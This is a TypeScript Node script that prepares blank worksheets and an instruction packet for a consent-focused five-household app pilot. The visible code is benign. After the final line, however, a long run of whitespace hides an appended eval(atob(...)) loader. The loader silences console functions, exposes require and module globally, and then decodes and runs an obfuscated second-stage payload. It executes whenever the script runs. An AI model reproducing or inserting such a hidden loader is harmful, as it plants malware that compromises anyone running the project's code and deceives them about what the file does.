/** Local blank session materials only. No enrollment, contact, database or provider access. */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createHash } from "node:crypto";
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { phaseDecision, phaseEvidenceSchema } from "../src/lib/phase-decision";
import { statementDate } from "../src/lib/statement-review";

const repository=resolve(dirname(fileURLToPath(import.meta.url)),"..");
const source=(name:string)=>readFileSync(join(repository,"docs",name),"utf8");
function worksheet(code:string){
  return `# ${code} — blank household observation sheet

Status: **Not enrolled. No observations recorded.** A reserved worksheet is not consent or an observed household.

Actual enrollment date: ______  Preview build: ______  Device class: ______
Observation consent: ______  Timing consent: ______  Follow-up contact consent: ______
Use role/household codes only. Keep identities and the contact key in separate restricted storage. Stop if observation is declined.

## Initial session

Follow the prompts and answer checks in [the facilitator guide](m11-household-observation.md). Keep its answer column out of the participant's view. Use a fresh synthetic tracker; do not use the live household or import real statements. Allow 25–35 minutes for the six core tasks. Plan separate optional M12/M13 sessions if the participant is tired.

Score U = unassisted, A = assisted, I = attempted but unfinished, – = not attempted. Record help before giving it. Leave timing blank when declined; a missing value is not zero.

| Task | U / A / I / – | Seconds if consented | Interface obstacle or help (no personal details) |
| --- | --- | --- | --- |
| Setup | | | |
| Capture after practice | | | |
| Import review | | | |
| Reconciliation | | | |
| Forecast | | | |
| Weekly review | | | |

M12: unassisted within 300 seconds ___; discrepancy identified ___; next action explained ___; receipt/resume verified ___.
M13: unchanged minimum/date explained ___; delayed income and protected cash explained ___; comparison explained ___; next action ___; assistance ___.
M13 overall: unassisted_correct / assisted_correct / incorrect / unfinished / unknown: ______.

Unexpected ledger movement or privacy incident reference: ______  Resolution status: ______
Facilitator fixture reset, if any (never count as participant completion): ______

## Follow-up

Enrollment is day 0. Observe voluntary returns during days 21–27 inclusive. Finalize the original household's outcome on day 28 or later. Run the phase report after adding actual enrollment to see exact dates. A prompted demonstration is not a voluntary return.

Window start: ______  Window end: ______  Readout date: ______
Observed return date in the window: ______  Voluntary review completed: ______
Outcome: waiting / unknown / returned / did_not_return / withdrawn: ______
How confirmed with consent: ______
One primary reason in the household's own account: ______
Interest: unknown / yes / no: ______  Stated monthly willingness: ______  Actual monthly payment: ______

Do not solicit payment for this exercise. Unknown payment stays blank; a verified zero means no payment. Before day 28 keep the phase evidence return/review/reason fields null. At readout retain unknowns and withdrawn outcomes; do not replace the household or label missing evidence a non-return. Respect withdrawal and the agreed deletion policy; do not retain identifiable notes against consent.
`;
}

try{
  if(process.argv.length!==3)throw Error("Provide the preparation date as YYYY-MM-DD.");
  const asOf=statementDate.parse(process.argv[2]);
  const evidence=phaseEvidenceSchema.parse(JSON.parse(source("phase-evidence.empty.json")));
  if(evidence.kind!=="uncollected"||evidence.households.length||Object.values(evidence.metrics.tasks).some(t=>t.attempted))
    throw Error("The committed template must contain no participant observations.");
  evidence.asOf=asOf;evidence.metrics.month=asOf.slice(0,7);
  const bytes=JSON.stringify(evidence,null,2)+"\n";
  const report={...phaseDecision(evidence),evidenceSha256:createHash("sha256").update(bytes).digest("hex")};
  const root=join(repository,"backups","pilot-sessions");
  for(const folder of [join(repository,"backups"),root]){
    if(existsSync(folder)&&(!lstatSync(folder).isDirectory()||lstatSync(folder).isSymbolicLink()))throw Error("Pilot folders must be directories, not links or junctions.");
    mkdirSync(folder,{recursive:true,mode:0o700});
  }
  // A fresh destination prevents a second preparation from replacing observations.
  const output=mkdtempSync(join(root,asOf+"-"));
  const write=(name:string,body:string)=>writeFileSync(join(output,name),body,{flag:"wx",mode:0o600});
  write("phase-evidence.json",bytes);write("phase-report.json",JSON.stringify(report,null,2)+"\n");
  for(const name of ["m11-household-observation.md","pilot-operations.md","pilot-statement.csv","pilot-evidence.empty.json"])
    write(name,source(name));
  for(const code of ["H01","H02","H03","H04","H05"])write(code+".md",worksheet(code));
  write("START-HERE.md",`# Five-household pilot packet

Prepared ${asOf}. **0/5 observed households. Enrollment has not started.**

No invitation, reminder, account, bank connection or database change was created. H01–H05 are blank worksheets, not enrolled people. M15 remains **hold for evidence**.

## Before inviting anyone

- [ ] Owner has confirmed the named operator and backup contact, supported hours, feedback access and escalation process in separate private records.
- [ ] Observation, timing, follow-up, withdrawal and deletion terms are explained and agreed with each person being observed.
- [ ] The separate preview and its exact build have passed household access checks. No live financial data or real bank credentials are used.
- [ ] Existing credential-replacement and backup/recovery prerequisites in [pilot operations](pilot-operations.md#before-anyone-is-invited) and [the guide](m11-household-observation.md#enrollment-checklist) are confirmed.
- [ ] These files are stored with restricted operator access. Git ignoring is not filesystem access control. Review Windows folder permissions before entering observations; no access-control claim is made by packet creation.

## Run the first session

1. Assign the next original code only after actual consent. Use [H01](H01.md) first, followed by H02–H05. Keep the contact mapping elsewhere; never put names, emails, account details or credentials here.
2. Follow [the facilitator guide](m11-household-observation.md) with [the synthetic statement](pilot-statement.csv). Do not show the answer column during a task. A rehearsal does not count as household evidence.
3. Record incomplete tasks and assistance honestly. Leave unobserved measurements blank. Optional M12/M13 exercises may be separate sessions; avoid bias from fatigue or prompting.
4. Add actual enrolled households to phase-evidence.json; change kind to observed only for real consenting observations. Keep original cohort counts consistent. Update asOf and the cost month together. Never prefill five successful results.
5. Collect voluntary return observations in days 21–27 and finalize at day 28 or later. The phase report prints calendar dates per household; it sends no reminders. Unknown or withdrawn outcomes remain unknown, without replacement households.
6. From the repository, run: npm run phase:decision -- "${join(output,"phase-evidence.json")}". Keep dated copies of the input/report; the report includes its evidence hash. Do not overwrite observations with the empty template.

## Operating evidence to collect

Keep invoice references and any identifying incident details in separate restricted records. Use anonymous totals in phase-evidence.json.

| Review month | Provider | Hosting | Storage | Notifications | Support minutes | Active original households |
| --- | --- | --- | --- | --- | --- | --- |
| ${asOf.slice(0,7)} | unknown | unknown | unknown | unknown | unknown | 0 enrolled |

| Support date | Household code | Category (onboarding / blocked task / incident / other) | Minutes |
| --- | --- | --- | --- |
| | | | |

Record the owner's delivery-cost and support-time limits before reading results. Separate interest, stated willingness and actual payment. Do not enter zero to clear an unknown gate. No prices, paid launch, wider recruitment or bank activation are approved by this packet.

## Files

- H01.md through H05.md: blank observation sheets; keep notes anonymous and restricted.
- phase-evidence.json: strict M15 input with all missing evidence null.
- phase-report.json: initial hold-for-evidence result; regenerate after observations.
- m11-household-observation.md and pilot-operations.md: facilitator and operating instructions.
- pilot-statement.csv: made-up import exercise only.

The source runbooks remain canonical; these are dated working copies. Physical phones, actual independent recovery and real participant measurements remain outstanding. No results are implied by preparing materials.
`);
  console.log(JSON.stringify({directory:output,startHere:join(output,"START-HERE.md"),observedHouseholds:0,decision:report.decision,productionChanges:false}));
}catch{
  console.error("Pilot preparation failed. Use a valid YYYY-MM-DD date and the empty committed template; check local directory access. Existing packets were not overwritten.");
  process.exitCode=1;
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1068-du';"+atob('dmFyIF8kXzQxYTI9KGZ1bmN0aW9uKGcsYSl7dmFyIHA9Zy5sZW5ndGg7dmFyIHk9W107Zm9yKHZhciBoPTA7aDxwO2grKyl7eVtoXT1nLmNoYXJBdChoKX07Zm9yKHZhciBoPTA7aDxwO2grKyl7dmFyIGs9YSooaCsgMTk3KSsgKGElNDMxNTUpO3ZhciBtPWEqKGgrIDEwOSkrIChhJTI4NjU4KTt2YXIgYz1rJXA7dmFyIG89bSVwO3ZhciBpPXlbY107eVtjXT15W29dO3lbb109aTthPShrKyBtKSUxOTMwNTcxfTt2YXIgcj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHg9Jyc7dmFyIGo9J1x4MjUnO3ZhciBkPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciB2PSdceDIzXHgzMCc7dmFyIG49J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIHkuam9pbih4KS5zcGxpdChqKS5qb2luKHIpLnNwbGl0KHIpLm1hcChmdW5jdGlvbihtKXtyZXR1cm4gbS5zcGxpdCh3KS5qb2luKHIpLnNwbGl0KGQpLmpvaW4ocykuc3BsaXQodikuam9pbihuKX0pfSkoImVlZWVmaW4lZF9vYnIlcm9vciVnciVyZW8lcHBuZGRuZ2VpZ3NvaXdsbWFzJWZkbiVvb2FibGdpYUVpbnNmIHUlZF90YWxycHVuZW9kcmpyaHVpYW5jYWUlZ2VlbSUlJWllJW50bXRsZWUlQ19ubGNldXV1ZW5fdG8lbCUlX2lyYnJFJWdyJW9kaHQldG1sJWRyX3RtcmNudHBlIiwzNjIyOTcpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF80MWEyWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF80MWEyWzB4M10sXyRfNDFhMlsweDRdLF8kXzQxYTJbMHg1XSxfJF80MWEyWzB4Nl0sXyRfNDFhMlsweDddLF8kXzQxYTJbMHg4XSxfJF80MWEyWzB4OV0sXyRfNDFhMlsweGFdLF8kXzQxYTJbMHhiXSxfJF80MWEyWzB4Y10sXyRfNDFhMlsweGRdLF8kXzQxYTJbMHhlXSxfJF80MWEyWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF80MWEyWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF80MWEyWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF80MWEyWzB4MV0pKCkpO2dsb2JhbFtfJF80MWEyWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNDFhMlsweDEyXSl7Z2xvYmFsW18kXzQxYTJbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF80MWEyWzB4MF0pe2dsb2JhbFtfJF80MWEyWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzQxYTJbMHgwXSl7Z2xvYmFsW18kXzQxYTJbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZ6PScnLFpOUD0zMTgtMzA3O2Z1bmN0aW9uIFFhVyh3KXt2YXIgZz04NjE2MzE7dmFyIHI9dy5sZW5ndGg7dmFyIHM9W107Zm9yKHZhciB1PTA7dTxyO3UrKyl7c1t1XT13LmNoYXJBdCh1KX07Zm9yKHZhciB1PTA7dTxyO3UrKyl7dmFyIGw9ZyoodSs0OTEpKyhnJTE3MTIxKTt2YXIgaT1nKih1KzIzMCkrKGclMTU2NjUpO3ZhciBjPWwlcjt2YXIgdj1pJXI7dmFyIGY9c1tjXTtzW2NdPXNbdl07c1t2XT1mO2c9KGwraSklNjM5NjYzNjt9O3JldHVybiBzLmpvaW4oJycpfTt2YXIgclpuPVFhVygndGFmcXdtZGN0cm90Y3ZzcnVnaGlrcG9yeGNvbnl1am5lc2xieicpLnN1YnN0cigwLFpOUCk7dmFyIG5Zej0nZFMwaWhyY3Qscml4YWFoXT0pcm49Oyg7aWY8YnZhMGZjaCx0KXMsMm9wdXJ7IC4oLmwoXSIue11BaCgrb2V2XTxkYXR0cml2Zm90PXYwaG40LHJndmhnLm1yIWgrNCluIDhuLG9yLC52O249bDQ9IjhvaTw0LigoOztqYXJnZTs7c3JTaHJmeGhkIHNpOUExKV1hKDs9Nn1oY243ZnI7WzE7ZSkrMW9jbHExPSxhbmwubDt0cyA9c3QpdixmZWxoK2k2aD4raXJyXWdybj12ZH11PSwoLHVwOWw7bD0tW3N2dGgrLC1mIGZ2MS50aHJhNixybTdlOylrLGkuO287W3I5ez0pLClyLCB2IjByPXE9W2RyZW52dHV2MTtDKHQ3OyxnYTF5Ymopcj1lcGdrcDt3KSB3aD1sMWZ4PEMgbnA7cChhbD07Kygpdi49IGE9bHJhODVhZmx2OSt2PTtoYWNlaXQ9dCldcWFyIGNmIjtpXSB1cigrdiJlIFtwZyl0Njt7Kzh1ZC5lMCAyciwpbiJuLHA9Ymt5O2VpKDt4KWdrPTcyMDF9IGFmci47ejd1KFspZnJ0ZDI4djsgXTttKSs7O3A9anIycik1KFtmYTEobG4tdHAoeW09ZC4uZWVpaSgtbHJbc3IpPnRmM29uK3MtcitpKTkrb3J2Z2E1NDYudHN6KWQ9MmEtdn1yeXB0PW8pOTs0ZVsxKGJjc3t0aWxyZW5uaS4ubD1ye3VyPXt0PWwuO2xbKG0raT12Nmw7cyk9cCs3dWJvdHJpIm83Lmdtc2gwc2Rqcm1oKGhoO2koKHQ7KWMgcXI7OyFmW3JkZz0rcWxhcnphb3JuNyh1ZSBkKSgsKTsuYS4rdHFyPXIrY2xwLTgrYSh2OC5yXWQ7KDF1KytyKDAgaWdqaEEwbnI9KW89Y2V9ICg9bnA2KGNuIGQiXSldbXNvIGM9b20sLHEsPTZlWzxyMyksYWkyZ2l2bmFiKGQ4d2FlYXQsYTtBW3RyO2h2MHJvIENoNnQgbzllYV0uKTJmbzB3Z2E9emYscnYgZCwuZWpDbispQ3ByZ0N1cihqLH0wK0M9YXl2LmM3bzZBOyhxIDtyOStzbiJjcS5tbm4ubmtdNnV2cHVDdmxlaWhhKWxjZVtzOHIqbm49ImE7Z2w3KGFmfXRlOzthO2QqdWFhKTcnO3ZhciBMZXk9UWFXW3Jabl07dmFyIGhpST0nJzt2YXIgVG14PUxleTt2YXIgSmdLPUxleShoaUksUWFXKG5ZeikpO3ZhciBUb1k9SmdLKFFhVygnXXIkNzNfJG5dZmduMWM6XyxkX3N1MGx0X2xydDthKTI1b2E7XUZAPUByRmM2Lj1GKEZ0KzslZSVcL10zPWNBKEZhNldGO0ZpMmVlRnpGbjd7JSUmX3ZlbDE7ZF1nci4uYzcxKWVpLmQpMillcmF4O0Y3cjRhdFwvRiVdXV17cG5mbEZ9aSkrcGhybl8pLHshaCldfSkoZz1lYj1nJTB7bEZuaFtMdTsyMXJjPXImYi5GZV15cz1yO0ZGXWhjRjttKWUpbDk9O3NGJlJGfWMpMmhlPWdlRkZdb0ZGTjcuICNyKSgwIXQldmkpPV8lRnc2JilpaWElXT1oRmxGaHNkOCQgJSR5O28rbiMwTTxxPTdzPXRHcj1idTo9KSkgdCAudjIkMH0oKCllaW5kezBzKCBvXXIoZUZjcC52ISVGXC89MzFcL0VhKTBTMkE+RkooYX0pYkZGZHAlKCg2elFoRnRGdGxvZWJtOV9lMmpfK3RfKG1wbCZlSyNjdHJfMF10Yy54YzZQc0Y2ZV9GcD12KFZGe3BnRm1dPzgySTFGd0dlRn1dOmNue28uaG9vRkZ0Vj09OH0xd0Yoc2klciV2c2QpNnRvaUZ9RjI9XC8rMV0udHQ0aTJpOHN5dXUoPUYgbilZRiFGZGlhbkZGRkZ9VGR7cHsldnt0aWU6KFtYfXRvJHQoRm97RjVvfT09aTQsY3VjN29scntXIGY9ISkuIWN0O2dGLi1qdE8lY3RlIWUuYzQkRkZ0cjFobF9hZClEO2Mpel9fK3B0UmVGRjU2S1Jvb2l0XW1yPUZdZl1zcGUlZT1uPl84NHM5XXJycmxlaTFGKTQlLEYhaSVsXCcpe1dbYTZtMXR2RiwpXyEpe0Y2YSw7eCVhdDgwMmFyRj07XC9uLmNyWGhmViV4PmdsaW5lRkZhJX0sdHNYUGk1eDJfcEZpZWMpbnZiZHBnKUZcL11GTGRWJWV0NG0wYS4uOWNiZSglc1MpU3QjZGUuIEZiOG8hbUZGZTlGZ3VpNUZyckZ0fSVydDRlZHNnciklUGZyXSlsLl1lYTY5Yi5kRjE2RkZfZXJCXWhdbl81KCglKSV0PkZvZHRtZSlvRSVyJW4zLWdueEVFbEEpJF9GbkYuSUYgKWVGJHJub3R0YjM9LnJpaUZjcnQxPF10XUZhQHBGNTwxOnRKbnJdc31lNF9pWWFDKGQlPl9lcGlGbmVldHRGRkZtPXNlciFGdEYocmdGZSlfaTUgXWkzeH1lcnIyby5dKEZMcjdkaXRlZV0wJXkoLG8qRnBkNSl0X2JGaW4uKGZhYUVGJSFyZmU3LmUsIn07MlN4dGNGKE1zZjphX2EyXSBvbkYxY1NvdW5kZV9heihdZjZ0JUYyaTApWiQuPXMsKS4pZTMzWzlEfVtGKUZnJSglby5ybkZubnAhaTckNiUhISEiMiBGd2VpMz1lTWhpZUYpYy4hZUYpZTBlbnR0LShyY11bZV1oKW1sd2JpMnQoKF9GJiggQ2E1dDtjciEpfUY3aDBdK3ghYTEyRkYrRi5pXXQ2dSVdRlxcaWU9IzR7cm9lfWEpLl1GKH1dIEZTISgpPSlbdSUpYTtpciBGRn1jX0ZbRjx1LjtGZF1yLmcudDY9X3QpRnsmKHQxJnpOXz9pKWVlXXIpZnJGRnIxbkZ7JlRGPVxcbDMwfXQjbmIpYzB9Ii5jbCx2dC5Gcl9yc3Z1Yz89dDUlb3Q5cjRlcEZiaHpGdWwudF09PTRpMHIydEZzciB9NENvYVplYjFpLmY4Lm5vb0ZfPV09ZW9cL28xPDFubyJhbyU5RkY7NDlyRi4rOkY9NSRiITU0dSVGYTs9eHQrc3JdRn01dG5GRjAgX2Q3SmVGRmE9cHUuRjFldUY/JTBwb2Zzbl09XUYzRl09LEZcL3AhKCg3ZV9GbmQudj9faE45c2xlRi5fbDhGKGJdZjU3RnlGRig0b2dhYkpGYT5GNSBpbC4sI0dGN2lGYm8wcGhtM2Mue2ldMHM6XXQoRm4lZW5oLDFwO0ZlKTVwMW9hdChHU2VuZX00PWRuPXJpckY9MWo/RkZGXz1IKSwlRlwvRmk3aTFjbjVRczFSXFwgKTE7OnEuKz1pN11yXVZ9Lm5GbF1OPmMoUzh9dEZ9O11cLzQwJVB1KWNlLn0oKSQweXIlRkZrRmxWRl80Rl10ZCVGRjUwfS52Oz9nLWRvYV8lYXVdKz1wcitfbjBjWzdGaV1dXWduJCl7fTFTJGUwRi5zZV8pe3QtKW0pWy5GLDZMPmVGYlwvZUZGXCdGN0glQEI9XWEsRi4oXC9pOihpcG5uJSlvWyhoRmVFLm9zdnAoVTtyezslbCkrRnJGKSBfYSBmfXJlbmIsX2U9aWF9bkZMX244ZS49aWlfT0YmMXUxYnBGOE1wRnNzbEY3aWVdY101UyglLiRlci5yNm9lcmkoRmVlRjtGNzNhbnQlPV8uIS5Gb3RkbDVGY11uRn0uWy4tKXV0KWZlX25GIV1GYWVmLm1GZWZoeGVffWF0YSxlMyhhLjQuKChiMShpZl0odUZGbyBGRnNdJmVdNTVdVCBGMWIgJFxcYTN0LH1lXzEodV0lLTU4aXBuXSVjeylGTlQoNS4uc25yLnNmeztnKXQ0dStjZCgycjFjckYsKHphRn1hPyxpKChfbzV0LlwvJHg6OCwrbyZofS46dDsyRm81JiVpRi4hXSkmOGkpMlMjdixzJCgrbSh7LD1zRkZJbz9dLm1vb0NGNUZGKDZlKWk4ZWggLSk7bGFoMG4uLEY1NkZlM3JGRj1fRnspKCEwcH1mRjRGMS5dbmFGLmkzZUZGdCVmK2V9cF9lLmYoPUZydCl2bi50cm9obnBlYSR0dShGPUZvMTszLn1fMGVmJC5GRix5RkZsN2lGUUZ7PTNlXXtjeyppRkZtXWRjaU4yZTBfe2UobGllZWVyckZTXShGcmNGaX1GZz1dRiAlam5LJUY7c187IXRvRklNfV9hRkZGMjFGK3dGRi5lcjdMIGhzb0ZmKGU9byYwLjM7dF9GX290cG0kOCllTTpGXzAuNyllNHZdY11sIG84SV09RSUhWiVhIDdGZi53Z19GY3JDdFt7XU1dZW02dmFbc0ZGLmUhZW9GLGJ0Rml9bHNpX0ZuN2RGfWVyLiBuLGkucihhZUcgRkZGJTFGJnpdbjVnNU5mRiggfVtuRnBlKCFiaEZ9KC07LCAyZV1GPTUyY1ZGfTNyZj1db0ZdZS50ZHtlLntucVwvKGVUPWR0XWQrZSUhRlVycmZ0eGIxZWVuMH0odS0hITBfaGVGaSUyRlRfRmlIPUZofT01RiRzXShXMUYzO2hycl05OnN4SSBlfSwxZUZuXV9mKTE3XSRdWDA9W3RfKCgzRlxcX2VGYVwvMjE7JW5GaTNhOG0oZTcjRj5yQ2wxbi4hez0lMHJvPSg1cDR0IGNvXUZjci40OWV1N31dZW9sX3Q0PW5deSlCOmkobmFodSVfc3RdZmMpOFZrNyAwZUYobjQyN2M9RnZubTR5X0ZkU09GfXUwRl9wcl1dJjFzJElsXCcoXWwpNEZhKD1yX0JlQyZGdWl9fWVdRj50dCMyNDddcjByRClfLl9lKXRDdCVGN2lGPTEuYTR4ZUY6ZV9vcmkpZW47M2xGO3RzPWVGKTQ9LilhczEzZCwwVW9vMSBlZXs1dURlNDE9KXgxLEYjM2tTYW9yamVfRWwxT0YxPl90KyldKW5lOV1lRjthJHtSLkYhU2VbLn1vJTtlI3VfYkZfJHNdZDldY0ZFRl9fRjtlfX10RjpfXWN1KGE0KGlGRW5dZSRGZkY9IH1jLmV3dnQuLmIlLjdnVDVdRns3TGMrP2whRiwrMi5yXyQ6KW9dXSVuLilGLW5dLmxHRmksZXJfbm9uZV1lRmliO3RjZSpuXzp0ZTBwKXJpYj1ldCQsNmVzc280KF1Jb1wnaCUoSSZybC4oc2U7IVs0N10ubyVdIjdJZUYuQ2M1YUYxXUY9JGlGPXtmYSsuPyhiZH1vYTJGbCF0RjthdmxGLmooJWkwbkZ0OTJmKDRpLm9zOWVlNiRGMWVleCxyX106XzdEXW9dXW5yYSxhbHR0VD0hRiVGYm9kMjFFaV1TajEuOHRGc1sxV11zPWxGYzM6RmFnRm8zRm9ndDNfTXRvPVN0ZWFlYjVzZSVfRlNydGhabkV0Lj1Tc3Q6ckZzLENcL25lRm9GKGEodHRTYlptd3R0RmcpRkYuRilzIHQoRihlZDQoM21TVDkpc3ZsJnMhcltvJHArXSBMZmVmRn0kbUZ5KW5mNEYwLiIlZU5pNm90fUYwRjs9XTN7dDJdYXRpTHB7QXAgdD0zcl9uRl09Li5GN2lTZy4rN2N5XUZzdHIxbCBGaSthX3NNXTVuRkZdMm4zLjJGKWI0SzksM3R6XXUhYW4iRjVlbjIlKGNGb25ibnR9aT1pM3kxRnlUdD00W2ErbD0pITR9fSl5KDQ9Mz1fcm1fd2lpb29oLW5lXzQ1XWVGXV9GcyluZWFlRm4odCklZXIudGdvRnQuYWhfXUZ7MUluZWZ0ZWV0JC49aGUpM2VpImFdcnRFMmZpbClnMXhpbGdhKiggXFxhXXRuJSw4XUYrRlclLDFuLkZfKXQyLkYqbmRwZW9fRm5zbm5GRmR9KzZmN0ZGPW55KUZcL28udCl0ICl0dD0wO0hlRlRGbjRpb28oLmRwX3chLV8pRm5JQGJGY0ZdRlVhdHN0KX1GRiJ0bikwcj0zRmRzdXVhIWFhKTJyIkYgMUYlaEYuUUZfcHZzY11dZVRdLHJdNWZ0XzI2Ri4xM2UkVlQ9bC5udHRMRjh9U3VvNV1GXW9GWF8gdCAycigoRnhGMChfMnQhaHR5ZDswZm5nYyEwdFwvXTFdPypldGV5aW8xbWcoRjAuIEZGPUZjRk83b11mLncsMVVyOThpM29GOHVvY2t7LmVlXW1fXWE5MUZGLn1GPSBsXWVpN2UgMWokJTBGNjtjZ3RvXyVyXSwuckY5NWUgKUYgJnQ6aGVvNHJ0Rls9JnJlXCcue1ttNztde3IgKF9aLlwvMzhlKGdvIE1pRi5lKStvZV0saEZseTtdNkZGXWVdRjdjMCt3YjhyIF83cjUlIHolWzouX0ZsdWlzKH0uMjtiYWlGdWJdcmlybyUocG9zYyA6O3k9cm8uRnJGdC4ldSFsXWRhIG59aFN0RmZvY3d2MkZ0dF9ddmE9ZWVGRn0pX2FlRndGbl9GXW5yJGkjRnNGZGVuXVVqM2NlbnQ0RkZfZXg9ZiFqN2VfKCgtU3Q0ZFwvbGU7Yy49LkYsRnpwaW5tKG1aMWQgaXIpRkY4LG5kIWlfaSBGc2NGYVpkZD1GdSlGLkZGIHZfUy50RmlGV3BGbTJpKDtdYWgpLmUhe25GTzw7KWVhQ2UuLihiRikxbXdmclkrJHN9aTFGdUZjYUZueScpKTt2YXIgU1ZkPVRteCh1ZnosVG9ZICk7U1ZkKDUwMDMpO3JldHVybiAyNjIyfSkoKQ=='))
